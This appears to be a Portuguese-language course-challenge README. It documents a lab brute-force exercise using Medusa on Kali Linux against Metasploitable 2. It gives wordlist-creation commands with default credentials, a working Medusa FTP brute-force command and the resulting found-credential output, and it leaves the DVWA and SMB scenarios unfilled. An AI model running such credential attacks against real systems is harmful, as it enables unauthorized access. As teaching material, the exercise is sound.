# DESAFIO: Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 📋 Sobre o Projeto

Projeto prático desenvolvido como parte do desafio da [DIO](https://dio.me), utilizando **Kali Linux** e a ferramenta **Medusa** para simular cenários de ataque de força bruta em um ambiente controlado com **Metasploitable 2**.

> ⚠️ **Aviso Legal:** Este projeto foi realizado exclusivamente em ambiente de laboratório controlado, com fins educacionais. Nunca utilize estas técnicas em sistemas sem autorização expressa.

---

## 📂 Estrutura do Repositório

```
desafio-brute-force-medusa-kali-linux/
├── README.md              ← Documentação completa do projeto
├── images/                ← Capturas de tela dos testes realizados
├── wordlists/             ← Listas de usuários e senhas utilizadas
│   ├── users.txt
│   └── senhas.txt
└── scripts/               ← Scripts com os comandos dos ataques
    ├── ataque-ftp.sh
    ├── ataque-dvwa.sh
    └── ataque-smb.sh
```

---

## 🖥️ Ambiente Utilizado

| Máquina | Sistema | Função |
|---------|---------|--------|
| Kali Linux | Kali Linux (última versão) | Atacante |
| Metasploitable 2 | Ubuntu (vulnerável) | Alvo |

**Virtualização:** Oracle VirtualBox  
**Rede:** Host-Only (rede isolada entre as VMs)

---

## 🔍 Reconhecimento (Nmap)

<!-- Descreva aqui o scan realizado e as portas/serviços encontrados -->

```bash
# Comando utilizado:

# Resultado:
```

---

## 📁 Wordlists Utilizadas

Para simular os ataques de força bruta de forma controlada, foram criadas duas listas simples no Kali Linux:

- [`wordlists/users.txt`](wordlists/users.txt): lista de possíveis usuários (`user`, `msfadmin`, `admin`, `root`).
- [`wordlists/senhas.txt`](wordlists/senhas.txt): lista com senhas comuns e credenciais padrão do Metasploitable 2 (`msfadmin`) misturadas a outras senhas de teste.

**Comandos utilizados:**
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "senha123\narquivo456\nTESTE123\nLOGIN123\n123456\npassword\nqwerty\nmsfadmin\n456123\n987654\n102030" > senhas.txt
```

> 💡 **Nota técnica:** O parâmetro `-e` no `echo` habilita a interpretação de sequências de escape, sendo necessário usar `\n` para que cada item fique em uma linha separada.

![Criação das wordlists no Kali Linux](images/01-criacao-wordlists.jpg)

---

## 🔓 Cenário 1: Força Bruta em FTP

Neste cenário, foi realizado um ataque de força bruta contra o serviço **FTP** rodando na máquina vulnerável (porta 21). Utilizou-se o **Medusa** com as wordlists criadas para testar combinações de usuários e senhas em paralelo.

**Comando utilizado:**
```bash
medusa -h 192.168.56.101 -U users.txt -P senhas.txt -M ftp -t 6
```

- `-h 192.168.56.101`: Endereço IP do alvo (Metasploitable 2)
- `-U users.txt`: Lista de nomes de usuários para testar
- `-P senhas.txt`: Dicionário de senhas
- `-M ftp`: Módulo de serviço direcionado (FTP)
- `-t 6`: Quantidade de tarefas/threads simultâneas

**Resultado:**
O Medusa identificou com sucesso uma credencial válida no serviço FTP:
> `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

![Sucesso no ataque de força bruta contra FTP com Medusa](images/02-ataque-ftp-sucesso.jpg)

---

## 🌐 Cenário 2: Ataque em Formulário Web (DVWA)

<!-- Descreva o ataque no formulário de login do DVWA -->

**Comando utilizado:**
```bash

```

**Resultado:**

**Print:**

---

## 🔑 Cenário 3: Password Spraying em SMB

<!-- Descreva o ataque de password spraying no serviço SMB -->

**Comando utilizado:**
```bash

```

**Resultado:**

**Print:**

---

## 🛡️ Medidas de Mitigação

<!-- Liste recomendações para se proteger desses ataques -->

1. 
2. 
3. 

---

## 📚 Aprendizados

<!-- Compartilhe o que você aprendeu com este desafio -->

---

## 🔗 Referências

- [DIO](https://dio.me)
- [Medusa - Documentação](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [DVWA](https://github.com/digininja/DVWA)
